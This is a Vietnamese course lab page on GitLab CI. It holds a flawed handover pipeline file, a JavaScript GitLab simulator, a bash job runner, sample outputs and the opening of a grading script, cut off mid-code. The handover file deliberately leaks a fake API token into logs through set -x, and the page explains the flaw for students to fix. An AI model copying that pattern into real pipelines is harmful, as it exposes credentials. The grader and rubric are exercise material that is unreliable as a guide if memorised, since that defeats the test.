<p>Lưu các tệp dưới đây vào <code>jgc-lab/b76</code> (tên tệp ghi ngay trước mỗi khối). Tệp thứ nhất, <code>ban-giao.gitlab-ci.yml</code>, là bản bạn phải sửa:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu, deploy]

variables:
  API_TOKEN: "gia-tri-gia-viet-trong-yaml"

default:
  image: node:22
  tags: [jgc-lab]
  retry: 2
  cache:
    key: $CI_COMMIT_REF_SLUG
    paths: [.npm/, dist/]

.node: &amp;node
  before_script:
    - npm ci --cache .npm --prefer-offline

lint:
  &lt;&lt;: *node
  stage: kiem
  script:
    - node --check src/server.mjs

test:
  &lt;&lt;: *node
  stage: kiem
  parallel: 2
  script:
    - node --test

tich-hop:
  stage: kiem
  image: postgres:latest
  services:
    - name: postgres:latest
      alias: db
  variables:
    POSTGRES_DB: labflow_test
    POSTGRES_USER: labflow
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  script:
    - sleep 10
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

build:
  &lt;&lt;: *node
  stage: build
  script:
    - mkdir -p dist/ci
    - cp -r src package.json dist/
    - cp ci/smoke.sh dist/ci/

smoke:
  stage: thu
  script:
    - bash dist/ci/smoke.sh

deploy-staging:
  stage: deploy
  script:
    - set -x
    - echo "deploy staging $CI_COMMIT_SHORT_SHA"
    - AUTH="Authorization Bearer $API_TOKEN"</code></pre>
<div class="callout danger"><p><strong>Chỗ lộ bí mật nằm ở job <code>deploy-staging</code>.</strong> <code>set -x</code> làm bash in từng lệnh <em>sau khi đã thay biến</em>, nên dòng <code>AUTH="Authorization Bearer $API_TOKEN"</code> hiện nguyên token trong log (↪ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>). Chẳng hạn với token giả <code>gia-tri-gia</code>, bash in:</p><pre><code class="language-text">+ AUTH='Authorization Bearer gia-tri-gia'</code></pre></div>
<p><code>kho-bien.yml</code> đóng vai trang Variables của project. <code>nhanh_bao_ve</code> là các nhánh được bảo vệ:</p>
<pre><code class="language-yaml"># Dữ liệu cho bộ chấm, KHÔNG phải tệp của GitLab. Trên GitLab thật: Settings -&gt; CI/CD -&gt; Variables
nhanh_bao_ve: [main]
bien:
  - key: API_TOKEN
    value: gia-tri-gia-staging-0001
    protected: true
    scope: staging</code></pre>
<p><code>phut.json</code> là thời lượng <strong>giả định</strong> của từng job, tính bằng phút, để so các cách xếp job với nhau:</p>
<pre><code class="language-json">{ "lint": 2, "test": 6, "tich-hop": 5, "build": 3, "smoke": 2, "deploy-staging": 2 }</code></pre>
<p><code>phong.test.mjs</code> là tệp test thứ hai, để có hai tệp mà chia:</p>
<pre><code class="language-javascript">import { test } from 'node:test';
import assert from 'node:assert/strict';
import { trungLich } from '../src/dat-phong.mjs';

test('khác phòng thì không bao giờ trùng', () =&gt; {
  assert.equal(trungLich({ phong: 'A1', tu: 7, den: 9 }, { phong: 'B2', tu: 7, den: 9 }), false);
});</code></pre>
<p><code>gitlab-gia.mjs</code> là "GitLab giả". Máy soạn bài không có GitLab hay GitLab Runner, nên mọi kết quả về pipeline trong lab là <strong>mô phỏng</strong>. Nó giữ các quy tắc: <code>include:local</code> (tệp chính thắng), <code>extends</code> gộp sâu, mảng bị thay, <code>!reference</code>, <code>rules:if</code>, <code>needs</code> và thứ tự <code>stages</code>, <code>parallel</code>, biến Protected và scope. Nó <em>bỏ qua</em>: <code>include</code> từ project khác, <code>rules:changes</code>, tag, quyền người bấm, thời gian runner khởi động, và coi pipeline merge request là không được bảo vệ. Bạn chép vào, chưa cần hiểu từng dòng.</p>
<pre><code class="language-javascript">// "GitLab giả" của Lab 7. KHÔNG phải GitLab: chỉ giữ vài quy tắc của chương 6 và 7.
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

export const DONG_DAU = 'MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml';

// ---- đọc YAML: !reference, include:local, extends
class ThamChieu { constructor(duong) { this.duong = duong; } }
const SCHEMA = yaml.DEFAULT_SCHEMA.extend([
  new yaml.Type('!reference', { kind: 'sequence', construct: (d) =&gt; new ThamChieu(d) }),
]);
export const docYaml = (tep) =&gt; yaml.load(fs.readFileSync(tep, 'utf8'), { schema: SCHEMA });

const laBang = (x) =&gt; x !== null &amp;&amp; typeof x === 'object' &amp;&amp; !Array.isArray(x) &amp;&amp; !(x instanceof ThamChieu);
// Bảng thì gộp sâu; mảng và giá trị đơn thì bản sau thay hẳn
const gop = (a, b) =&gt; (laBang(a) &amp;&amp; laBang(b)
  ? Object.fromEntries([...new Set([...Object.keys(a), ...Object.keys(b)])]
    .map((k) =&gt; [k, k in b ? (k in a ? gop(a[k], b[k]) : b[k]) : a[k]]))
  : b);

const TOAN_CUC = ['stages', 'default', 'variables', 'workflow', 'include'];
const KE_THUA = ['image', 'tags', 'before_script', 'cache', 'interruptible', 'retry'];
// timeout trong default: chỉ có từ GitLab 19.6, sau cờ tính năng đang tắt =&gt; mô phỏng KHÔNG thừa hưởng

export function doc(tep) {
  let c = {};
  const goc = docYaml(tep);
  const includes = [goc.include ?? []].flat();
  for (const i of includes) {
    if (i.local) c = gop(c, docYaml(path.join(path.dirname(tep), i.local)));
  }
  c = gop(c, goc);                                   // tệp chính thắng
  const traCuu = (x) =&gt; (x instanceof ThamChieu ? traCuu(x.duong.reduce((o, k) =&gt; o[k], c))
    : Array.isArray(x) ? x.flatMap((y) =&gt; [traCuu(y)].flat())
      : laBang(x) ? Object.fromEntries(Object.entries(x).map(([k, v]) =&gt; [k, traCuu(v)])) : x);
  const noi = (job) =&gt; {
    const cha = [job.extends ?? []].flat();
    const nen = cha.reduce((a, ten) =&gt; {
      if (!c[ten]) throw new Error(&#96;extends tới job không có: &#36;{ten}&#96;);
      return gop(a, noi(c[ten]));
    }, {});
    return gop(nen, job);
  };
  const jobs = {};
  for (const [ten, tho] of Object.entries(c)) {
    if (TOAN_CUC.includes(ten) || ten.startsWith('.')) continue;
    const job = traCuu(noi(tho));
    for (const k of KE_THUA) if (!(k in job) &amp;&amp; c.default?.[k] !== undefined) job[k] = traCuu(c.default[k]);
    job.variables = { ...c.variables, ...job.variables };
    jobs[ten] = { ...job, chaMe: [tho.extends ?? []].flat() };
  }
  return { includes, stages: c.stages ?? [], workflow: c.workflow, jobs };
}

// ---- rules:if (==, !=, &amp;&amp;, ||, biến đứng một mình)
const dung = (bt, bien) =&gt; bt.split('||').some((ve) =&gt; ve.split('&amp;&amp;').every((phep) =&gt; {
  const m = phep.trim().match(/^&#92;$(&#92;w+)(?:&#92;s*(==|!=)&#92;s*(.+))?$/);
  if (!m) throw new Error(&#96;mô phỏng không đọc được: &#36;{phep.trim()}&#96;);
  const [, ten, toanTu, phai] = m;
  if (!toanTu) return Boolean(bien[ten]);
  const giaTri = phai.startsWith('$') ? bien[phai.slice(1)] : phai.slice(1, -1);
  return toanTu === '==' ? bien[ten] === giaTri : bien[ten] !== giaTri;
}));

const nen = { CI_DEFAULT_BRANCH: 'main' };
const day = (b, them) =&gt; ({ ...nen, CI_PIPELINE_SOURCE: 'push', CI_COMMIT_BRANCH: b, ...them });
const MR = { CI_OPEN_MERGE_REQUESTS: 'ban/labflow!1' };
export const SU_KIEN = {
  'push main': [day('main')],
  'push feat/a, chưa có MR': [day('feat/a')],
  'push feat/a, đang có MR': [day('feat/a', MR), { ...nen, CI_PIPELINE_SOURCE: 'merge_request_event', ...MR }],
  'lịch đêm trên main': [{ ...day('main'), CI_PIPELINE_SOURCE: 'schedule' }],
};

// null = không tạo pipeline; ngược lại: tên job -&gt; job có mặt
export function pipeline(c, bien) {
  if (c.workflow?.rules) {
    const l = c.workflow.rules.find((r) =&gt; !r.if || dung(r.if, bien));
    if (!l || l.when === 'never') return null;
  }
  const laMr = bien.CI_PIPELINE_SOURCE === 'merge_request_event';
  const jobs = {};
  for (const [ten, job] of Object.entries(c.jobs)) {
    if (!job.rules) { if (!laMr || c.workflow?.rules) jobs[ten] = job; continue; }
    const l = job.rules.find((r) =&gt; !r.if || dung(r.if, bien));
    if (l &amp;&amp; l.when !== 'never') jobs[ten] = { ...job, when: l.when ?? job.when };
  }
  return Object.keys(jobs).length ? jobs : null;
}

// ---- parallel và parallel:matrix: một job thành nhiều bản
export function cacBan(ten, job) {
  const p = job.parallel;
  if (!p) return [{ id: ten, ten, job, env: {}, soBan: 1 }];
  const bo = typeof p === 'number'
    ? Array.from({ length: p }, (_, i) =&gt; ({ CI_NODE_INDEX: String(i + 1), CI_NODE_TOTAL: String(p) }))
    : p.matrix.flatMap((truc) =&gt; Object.entries(truc).reduce(
      (ds, [k, v]) =&gt; ds.flatMap((d) =&gt; [v].flat().map((x) =&gt; ({ ...d, [k]: String(x) }))), [{}]));
  return bo.map((env, i) =&gt; ({
    id: typeof p === 'number' ? &#96;&#36;{ten} &#36;{i + 1}/&#36;{p}&#96; : &#96;&#36;{ten}: [&#36;{Object.values(env).join(', ')}]&#96;,
    ten, job, env, soBan: bo.length,
  }));
}

export const cacCan = (job) =&gt; job.needs?.map((n) =&gt; (typeof n === 'string' ? { job: n } : n));

// Job phải chờ ai? Có needs: đúng những job nêu tên. Không có: mọi job ở stage trước.
export function phaiCho(c, jobs, ten) {
  const can = cacCan(jobs[ten]);
  if (can) {
    return can.filter((n) =&gt; {
      if (jobs[n.job]) return true;
      if (n.optional) return false;
      throw new Error(&#96;&#36;{ten} cần &#36;{n.job}, job này không có trong pipeline&#96;);
    }).map((n) =&gt; n.job);
  }
  const bac = c.stages.indexOf(jobs[ten].stage);
  return Object.keys(jobs).filter((t) =&gt; c.stages.indexOf(jobs[t].stage) &lt; bac);
}

// ---- lịch chạy: cho = số job chạy cùng lúc; hong = các job cố tình cho đỏ
export function lich(c, jobs, phut, { cho = Infinity, hong = [] } = {}) {
  const chua = Object.entries(jobs).flatMap(([t, j]) =&gt; cacBan(t, j));
  const xong = {};                                   // tên job -&gt; kết quả từng bản
  const tongBan = (t) =&gt; cacBan(t, jobs[t]).length;
  let dang = [];
  let gio = 0;
  const daChay = new Set();
  while (chua.length || dang.length) {
    for (let i = 0; i &lt; chua.length; i += 1) {
      const u = chua[i];
      const truoc = phaiCho(c, jobs, u.ten);
      if (!truoc.every((t) =&gt; xong[t]?.length === tongBan(t))) continue;
      const duocDi = u.job.when === 'always' || truoc.every((t) =&gt; xong[t].every((k) =&gt; k === 'xanh'));
      if (duocDi &amp;&amp; dang.length &gt;= cho) continue;
      chua.splice(i, 1);
      i = -1;                                        // xét lại từ đầu hàng
      if (!duocDi) { (xong[u.ten] ??= []).push('bỏ qua'); continue; }
      const chiaViec = u.soBan &gt; 1 &amp;&amp; (!u.env.CI_NODE_TOTAL || u.job.script.join(' ').includes('--test-shard'));
      daChay.add(u.ten);
      dang.push({ u, het: gio + phut[u.ten] / (chiaViec ? u.soBan : 1) });
    }
    if (!dang.length) {
      if (chua.length) throw new Error('các job chờ nhau thành vòng');
      break;
    }
    gio = Math.min(...dang.map((d) =&gt; d.het));
    for (const { u } of dang.filter((d) =&gt; d.het === gio)) {
      const do_ = hong.includes(u.ten) &amp;&amp; !u.job.allow_failure;
      (xong[u.ten] ??= []).push(do_ ? 'ĐỎ' : 'xanh');
    }
    dang = dang.filter((d) =&gt; d.het !== gio);
  }
  return { tong: gio, daChay };
}

// ---- biến tới job: YAML trước, biến project đè lên (nếu qua được protected và scope)
export function bienCua(job, bienRef, kho) {
  const baoVe = bienRef.CI_PIPELINE_SOURCE !== 'merge_request_event'
    &amp;&amp; kho.nhanh_bao_ve.includes(bienRef.CI_COMMIT_BRANCH);
  const env = job.environment?.name ?? job.environment;
  const duAn = kho.bien.filter((b) =&gt; (!b.protected || baoVe) &amp;&amp; (b.scope === '*' || b.scope === env));
  return { ...job.variables, ...Object.fromEntries(duAn.map((b) =&gt; [b.key, b.value])) };
}</code></pre>
<p><code>chay-job.mjs</code> là phần <strong>chạy thật</strong>. Mỗi job được một thư mục mới, giống một máy sạch: chép mã, khôi phục cache, rồi artifact, rồi bash chạy lệnh. Nó không dùng container, không chạy <code>after_script</code>, và bỏ qua job có <code>services</code> vì cần PostgreSQL.</p>
<pre><code class="language-javascript">// Chạy THẬT before_script + script bằng bash. Mỗi job một thư mục mới, như một máy sạch.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { cacBan, cacCan, phaiCho, pipeline, bienCua, SU_KIEN } from './gitlab-gia.mjs';

const THEM_TEST = new URL('./phong.test.mjs', import.meta.url);

export const HONG = {
  logic: ['src/dat-phong.mjs', 'b.tu &lt; a.den', 'b.tu &lt;= a.den'],   // lịch nối đuôi bị coi là trùng
  route: ['src/server.mjs', "'/api/phong'", "'/api/phong-cu'"],   // /api/phong thành 404
  'cu-phap-src': ['src/server.mjs', "import http", ")( import http"],
  'cu-phap-test': ['test/dat-phong.test.mjs', "import { test }", ")( import { test }"],
};

function layMa(labflow, noi, hong) {                    // giống bước "git clone" của runner
  for (const t of ['ci', 'src', 'test', 'package.json', 'package-lock.json']) {
    const nguon = path.join(labflow, t);
    if (!fs.existsSync(nguon)) throw new Error(&#96;thiếu &#36;{nguon}: chạy lenh-chuan-bi.sh trước&#96;);
    fs.cpSync(nguon, path.join(noi, t), { recursive: true });
  }
  fs.copyFileSync(THEM_TEST, path.join(noi, 'test/phong.test.mjs'));
  if (hong) {
    const [tep, cu, moi] = HONG[hong];
    const truoc = fs.readFileSync(path.join(noi, tep), 'utf8');
    if (!truoc.includes(cu)) throw new Error(&#96;&#36;{tep} không còn đoạn "&#36;{cu}": dùng labflow của bài 0.1&#96;);
    fs.writeFileSync(path.join(noi, tep), truoc.replace(cu, moi));
  }
  // đánh dấu: tệp test nào được chạy thì ghi tên mình vào sổ DAU_VET
  for (const t of fs.readdirSync(path.join(noi, 'test'))) {
    fs.appendFileSync(path.join(noi, 'test', t),
      &#96;&#92;nimport soVet from 'node:fs';&#92;nsoVet.appendFileSync(process.env.DAU_VET, '&#36;{t}&#92;&#92;n');&#92;n&#96;);
  }
}

const chep = (tu, den, duong) =&gt; {
  for (const p of duong) {
    const nguon = path.join(tu, p);
    if (fs.existsSync(nguon)) fs.cpSync(nguon, path.join(den, p), { recursive: true });
  }
};

// Một bản của một job. kho = thư mục đóng vai cache trên MỘT runner; tu = artifact nhận được
export function chayBan(u, { labflow, goc, hong, kho, tu = [], bien = {} }) {
  const noi = fs.mkdtempSync(path.join(goc, 'job-'));
  layMa(labflow, noi, hong);
  const cache = u.job.cache &amp;&amp; !Array.isArray(u.job.cache) ? u.job.cache : null;
  if (kho &amp;&amp; cache) chep(kho, noi, cache.paths);        // 1. khôi phục cache
  for (const a of tu) fs.cpSync(a, noi, { recursive: true });  // 2. rồi tới artifact
  const lenh = [...(u.job.before_script ?? []), ...u.job.script];
  const soVet = path.join(noi, '.dau-vet');
  const r = spawnSync('bash', ['--noprofile', '--norc', '-c', ['set -eo pipefail', ...lenh].join('&#92;n')], {
    cwd: noi, encoding: 'utf8', timeout: 15000,
    env: {
      PATH: process.env.PATH, HOME: goc, DAU_VET: soVet, PORT: '20441',
      npm_config_offline: 'true', npm_config_audit: 'false', npm_config_fund: 'false',
      npm_config_update_notifier: 'false', CI_COMMIT_SHORT_SHA: 'abc1234', ...bien, ...u.env,
    },
  });
  if (kho &amp;&amp; cache &amp;&amp; r.status === 0 &amp;&amp; cache.policy !== 'pull') chep(noi, kho, cache.paths);
  const a = u.job.artifacts;
  let goi = null;
  if (a &amp;&amp; (r.status === 0 || a.when === 'always')) {
    goi = fs.mkdtempSync(path.join(goc, 'goi-'));
    chep(noi, goi, [...(a.paths ?? []), ...[a.reports?.junit ?? []].flat()]);
  }
  return {
    id: u.id, ten: u.ten, ma: r.status ?? 'quá giờ', ra: r.stdout + r.stderr, goi,
    vet: fs.existsSync(soVet) ? fs.readFileSync(soVet, 'utf8').trim().split('&#92;n') : [],
  };
}

// Cả pipeline "push main", cache coi như vừa bị xoá. Bỏ job có services (cần PostgreSQL).
export function chayPipeline(c, { labflow, khoBien, hong }) {
  const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
  try {
    const bienRef = SU_KIEN['push main'][0];
    const jobs = pipeline(c, bienRef) ?? {};
    const xong = {};
    const conLai = Object.keys(jobs);
    while (conLai.length) {
      const i = conLai.findIndex((t) =&gt; phaiCho(c, jobs, t).every((x) =&gt; xong[x]));
      if (i &lt; 0) throw new Error('các job chờ nhau thành vòng');
      const [ten] = conLai.splice(i, 1);
      const job = jobs[ten];
      const truoc = phaiCho(c, jobs, ten);
      if (job.services || truoc.some((t) =&gt; xong[t].some((k) =&gt; k.ma !== 0 &amp;&amp; k.ma !== 'không chạy'))) {
        xong[ten] = [{ ten, ma: 'không chạy', ra: '', vet: [] }];
        continue;
      }
      // artifact lấy từ đâu: needs (trừ artifacts: false) hoặc mọi stage trước; dependencies lọc lại
      let tuAi = cacCan(job)?.filter((n) =&gt; n.artifacts !== false).map((n) =&gt; n.job) ?? truoc;
      if (job.dependencies) tuAi = tuAi.filter((t) =&gt; job.dependencies.includes(t));
      const tu = tuAi.flatMap((t) =&gt; (xong[t] ?? []).map((k) =&gt; k.goi).filter(Boolean));
      const khoCache = path.join(goc, &#96;cache-&#36;{Object.keys(xong).length}&#96;);   // luôn rỗng
      xong[ten] = cacBan(ten, job).map((u) =&gt; {
        const kq = chayBan(u, { labflow, goc, hong, kho: khoCache, tu, bien: bienCua(job, bienRef, khoBien) });
        return { ...kq, coJunit: Boolean(kq.goi &amp;&amp; fs.existsSync(path.join(kq.goi, 'bao-cao/junit.xml'))) };
      });
    }
    return xong;
  } finally {
    fs.rmSync(goc, { recursive: true, force: true });
  }
}</code></pre>
<p>Hai chương trình nhìn hiện trạng, <code>01-hien-trang.mjs</code> và <code>02-hai-may.mjs</code>:</p>
<pre><code class="language-javascript">// Giờ chạy và cửa kiểm của một tệp CI. Dùng: node 01-hien-trang.mjs &lt;tệp-ci&gt;...
import path from 'node:path';
import { DONG_DAU, SU_KIEN, doc, docYaml, pipeline, lich } from './gitlab-gia.mjs';

const phut = docYaml(new URL('./phut.json', import.meta.url));
console.log(DONG_DAU);
console.log('thời lượng từng job lấy từ phut.json: SỐ GIẢ ĐỊNH, không đo');
for (const tep of process.argv.slice(2)) {
  const c = doc(path.resolve(tep));
  const jobs = pipeline(c, SU_KIEN['push main'][0]);
  const gio = [1, 2, Infinity].map((cho) =&gt; lich(c, jobs, phut, { cho }).tong);
  console.log(&#96;&#92;n== &#36;{path.basename(tep)}&#96;);
  console.log(&#96;push main: &#36;{gio[0]} phút (1 chỗ) | &#36;{gio[1]} phút (2 chỗ) | &#36;{gio[2]} phút (đủ chỗ)&#96;);
  for (const t of ['lint', 'test', 'tich-hop', 'smoke']) {
    const chay = lich(c, jobs, phut, { hong: [t] }).daChay.has('deploy-staging');
    console.log(&#96;  &#36;{&#96;&#36;{t} đỏ&#96;.padEnd(12)} -&gt; deploy-staging &#36;{chay ? 'VẪN CHẠY' : 'bị chặn'}&#96;);
  }
}</code></pre>
<pre><code class="language-javascript">// Smoke của tệp bàn giao trên HAI runner. Lệnh chạy THẬT; cache = một thư mục cho mỗi runner.
// Dùng: node 02-hai-may.mjs &lt;thư-mục-labflow&gt;
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { doc, cacBan } from './gitlab-gia.mjs';
import { chayBan } from './chay-job.mjs';

const labflow = process.argv[2] ?? '../labflow';
const c = doc(path.resolve('ban-giao.gitlab-ci.yml'));
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
const may = (ten) =&gt; path.join(goc, ten);
const chay = (ten, runner, hong) =&gt; chayBan(cacBan(ten, c.jobs[ten])[0], { labflow, goc, hong, kho: may(runner) });
const dong = (r) =&gt; r.ra.split('&#92;n').filter((d) =&gt; /^(&#92;d{3} |SMOKE)|No such file/.test(d))
  .map((d) =&gt; &#96;    &#36;{d.replace(/^bash: line &#92;d+: /, '')}&#96;).join('&#92;n');
const inRa = (tieuDe, r) =&gt; console.log(&#96;&#36;{tieuDe}&#92;n  smoke: mã thoát &#36;{r.ma}&#92;n&#36;{dong(r)}&#96;);
try {
  console.log('MÔ PHỎNG hai runner (cache của mỗi runner là một thư mục); lệnh trong job chạy thật bằng bash');
  chay('build', 'runner-A');
  inRa('1) mã tốt: build trên A, smoke cũng trên A', chay('smoke', 'runner-A'));
  inRa('2) mã tốt: smoke rơi sang runner B chưa có cache', chay('smoke', 'runner-B'));
  chay('build', 'runner-B');                         // B có bản build của hôm trước
  chay('build', 'runner-A', 'route');                // hôm nay mã hỏng, build trên A
  inRa('3) mã HỎNG, build trên A, smoke rơi sang B còn cache cũ', chay('smoke', 'runner-B', 'route'));
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Bộ chấm <code>cham.mjs</code> nằm ở phần Rubric. Đứng trong <code>b76</code> và chạy:</p>
<pre><code class="language-bash">node 01-hien-trang.mjs ban-giao.gitlab-ci.yml
node 02-hai-may.mjs ../labflow
cp ban-giao.gitlab-ci.yml ban-cua-toi.gitlab-ci.yml
node cham.mjs ban-cua-toi.gitlab-ci.yml ../labflow</code></pre>
<div class="callout warn"><p><strong>Cổng 20441.</strong> Job <code>smoke</code> được chạy với <code>PORT=20441</code> trên <code>127.0.0.1</code>. Nếu có chương trình khác đang nghe cổng đó, hãy tắt trước, không thì <code>smoke</code> hỏi nhầm app.</p></div>

<h3>Nhìn tận mắt 1: chậm ở đâu</h3>
<p>Chạy ở máy soạn (macOS arm64, Node 26.8.1). Số phút là <em>giả định</em> đưa vào mô phỏng, không phải số đo:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
thời lượng từng job lấy từ phut.json: SỐ GIẢ ĐỊNH, không đo

== ban-giao.gitlab-ci.yml
push main: 26 phút (1 chỗ) | 18 phút (2 chỗ) | 13 phút (đủ chỗ)
  lint đỏ      -&gt; deploy-staging bị chặn
  test đỏ      -&gt; deploy-staging bị chặn
  tich-hop đỏ  -&gt; deploy-staging bị chặn
  smoke đỏ     -&gt; deploy-staging bị chặn</div>
<p>"Chỗ" là số job chạy được cùng lúc. Ba điều đọc ra được:</p>
<ul>
<li>Đủ chỗ vẫn mất 13 phút, vì mỗi stage đợi job chậm nhất của stage trước.</li>
<li>Chỉ có một chỗ thì lên 26 phút. <code>needs</code> không tạo thêm máy.</li>
<li>Cả bốn phép kiểm đỏ đều chặn được deploy. Tệp này <strong>chậm nhưng đúng thứ tự</strong>. Khi làm nhanh, đừng đánh mất điểm tốt đó.</li>
</ul>

<h3>Nhìn tận mắt 2: cùng một lệnh smoke, ba kết quả</h3>
<p>Tệp bàn giao chuyển <code>dist/</code> (kết quả build) từ <code>build</code> sang <code>smoke</code> bằng <em>cache</em>. Mặc định, khi không có <em>distributed cache</em> (kho cache dùng chung giữa các runner, <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">bài 7.2</a>), cache nằm trên từng runner (máy nhận việc). Có distributed cache thì cache vẫn có thể trượt hoặc cũ, nên <code>dist/</code> vẫn phải đi bằng artifact. Chương trình dưới giả hai runner bằng hai thư mục; lệnh trong job do bash chạy thật:</p>
<div class="out">MÔ PHỎNG hai runner (cache của mỗi runner là một thư mục); lệnh trong job chạy thật bằng bash
1) mã tốt: build trên A, smoke cũng trên A
  smoke: mã thoát 0
    200 /health
    200 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE OK
2) mã tốt: smoke rơi sang runner B chưa có cache
  smoke: mã thoát 127
    bash: dist/ci/smoke.sh: No such file or directory
3) mã HỎNG, build trên A, smoke rơi sang B còn cache cũ
  smoke: mã thoát 0
    200 /health
    200 /api/phong
    200 /api/trung?phong=A1&amp;tu=8&amp;den=10
    SMOKE OK</div>
<p>Trường hợp 2 là lỗi "bấm chạy lại thì hết" mà mentor kể: job rơi đúng máy thì xanh. Trường hợp 3 tệ hơn nhiều. Mã đã mất route <code>/api/phong</code>, vậy mà <code>smoke</code> in <code>200</code> và xanh, vì nó kiểm <strong>bản build cũ</strong> còn trong tủ.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Cache · tủ đồ để tăng tốc</span><span class="lz-v">Mặc định, khi không có distributed cache, mỗi runner một tủ. Dùng tủ chung hay riêng thì vẫn có thể trống, có thể cũ. Chỉ để thứ tải lại được, như <code>.npm/</code>.</span></div><div class="lz-layer"><span class="lz-k">Artifact · thùng hàng gửi qua GitLab</span><span class="lz-v">Đi đúng từ pipeline này sang job sau. Dành cho <code>dist/</code> và báo cáo.</span></div></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "chạy lại là xanh, chắc runner chập chờn".</strong> Lỗi lúc được lúc không thường nghĩa là job đang dựa vào thứ không được bảo đảm: cache, tệp sót lại trên máy, thứ tự may rủi. Bấm chạy lại chỉ che triệu chứng. Cách tránh: hỏi "nếu máy này hoàn toàn trống thì job còn đúng không?". Cùng bài học với ngày 18/08/2026 của cuongthai.com: build xanh không có nghĩa là thứ build ra chạy được, nên phải kiểm đúng thứ sẽ đem đi.</p></div>

<h3>Rubric: bộ chấm 10 điểm</h3>
<table><thead><tr><th>#</th><th>Tiêu chí (mỗi dòng 1 điểm)</th><th>Bộ chấm kiểm bằng cách</th></tr></thead><tbody>
<tr><td>1</td><td>Mẫu dùng chung</td><td>Đọc YAML</td></tr>
<tr><td>2</td><td>Push <code>main</code> xong trong 9 phút</td><td>Mô phỏng với <code>phut.json</code></td></tr>
<tr><td>3</td><td>Phép kiểm đỏ thì không deploy</td><td>Mô phỏng, lần lượt cho từng job đỏ</td></tr>
<tr><td>4</td><td><code>parallel</code> và <code>matrix</code> đúng</td><td><strong>Chạy thật</strong>, đếm số lần mỗi tệp test chạy; cố tình viết sai cú pháp</td></tr>
<tr><td>5</td><td>Cache và artifact đúng vai</td><td>Đọc YAML + <strong>chạy thật</strong> với cache trống</td></tr>
<tr><td>6</td><td>Service CSDL</td><td>Đọc YAML (không chạy PostgreSQL)</td></tr>
<tr><td>7</td><td>Biến đúng và kín</td><td>Mô phỏng cấp biến + <strong>chạy thật</strong> job deploy</td></tr>
<tr><td>8</td><td>Đúng sự kiện</td><td>Mô phỏng bốn sự kiện</td></tr>
<tr><td>9</td><td>Hạn, ngắt, chạy lại, xếp hàng</td><td>Đọc YAML</td></tr>
<tr><td>10</td><td>Nói thật và giữ báo cáo</td><td><strong>Chạy thật</strong> với mã hỏng</td></tr>
</tbody></table>
<p>Lưu thành <code>b76/cham.mjs</code>:</p>
<pre><code class="language-javascript">// Bộ chấm Lab 7 — thang 10. Dùng: node cham.mjs &lt;tệp-ci&gt; &lt;thư-mục-labflow&gt;
// Mô phỏng pipeline + chạy THẬT lệnh các job. KHÔNG phải GitLab thật.
import path from 'node:path';
import os from 'node:os';
import fs from 'node:fs';
import { DONG_DAU, SU_KIEN, doc, docYaml, pipeline, lich, bienCua } from './gitlab-gia.mjs';
import { chayPipeline, chayBan } from './chay-job.mjs';

const [tep = 'ban-giao.gitlab-ci.yml', labflow = '../labflow'] = process.argv.slice(2);
const khoBien = docYaml(new URL('./kho-bien.yml', import.meta.url));
const phut = docYaml(new URL('./phut.json', import.meta.url));
const c = doc(path.resolve(tep));
const j = c.jobs;
const thieu = Object.keys(phut).filter((t) =&gt; !j[t]);
if (thieu.length) throw new Error(&#96;thiếu job: &#36;{thieu.join(', ')} (giữ đúng tên sáu job)&#96;);

const main = pipeline(c, SU_KIEN['push main'][0]) ?? {};
const KIEM = ['lint', 'test', 'tich-hop', 'smoke'];
const tieuChi = [];
const them = (ten, loi) =&gt; tieuChi.push({ ten, loi: [...new Set(loi)] });
const lenh = (job) =&gt; [...(job.before_script ?? []), ...job.script];

// chạy thật, mỗi kiểu hỏng một lượt
const luot = Object.fromEntries([undefined, 'logic', 'route', 'cu-phap-src', 'cu-phap-test']
  .map((h) =&gt; [h ?? 'tot', chayPipeline(c, { labflow, khoBien, hong: h })]));
const doJob = (l, ten) =&gt; (luot[l][ten] ?? []).some((k) =&gt; typeof k.ma === 'number' &amp;&amp; k.ma !== 0);
const xanh = (l, ten) =&gt; (luot[l][ten] ?? []).length &gt; 0 &amp;&amp; luot[l][ten].every((k) =&gt; k.ma === 0);

// 1. mẫu dùng chung
them('mẫu dùng chung: include có ghim, job Node extends', [
  ...(c.includes.length ? [] : ['chưa include tệp mẫu nào']),
  ...c.includes.filter((i) =&gt; !i.local &amp;&amp; !(i.project &amp;&amp; i.ref &amp;&amp; !['main', 'master'].includes(i.ref)))
    .map(() =&gt; 'include từ ngoài mà không ghim ref'),
  ...['lint', 'test', 'build'].filter((t) =&gt; !j[t].chaMe.length).map((t) =&gt; &#96;&#36;{t} chưa dùng extends&#96;),
]);
// 2. thời gian
const { tong } = lich(c, main, phut);
them('push main xong trong 9 phút (số giả định)', tong &lt;= 9 ? [] : [&#96;đang là &#36;{tong} phút&#96;]);
// 3. nhanh mà không bỏ cửa kiểm
them('một phép kiểm đỏ thì deploy-staging không chạy', [
  ...(main['deploy-staging'] ? [] : ['push main không có deploy-staging']),
  ...KIEM.filter((t) =&gt; !main[t]).map((t) =&gt; &#96;push main thiếu &#36;{t}&#96;),
  ...KIEM.filter((t) =&gt; main[t] &amp;&amp; lich(c, main, phut, { hong: [t] }).daChay.has('deploy-staging'))
    .map((t) =&gt; &#96;&#36;{t} đỏ mà deploy vẫn chạy&#96;),
]);
// 4. parallel và matrix
{
  const loi = [];
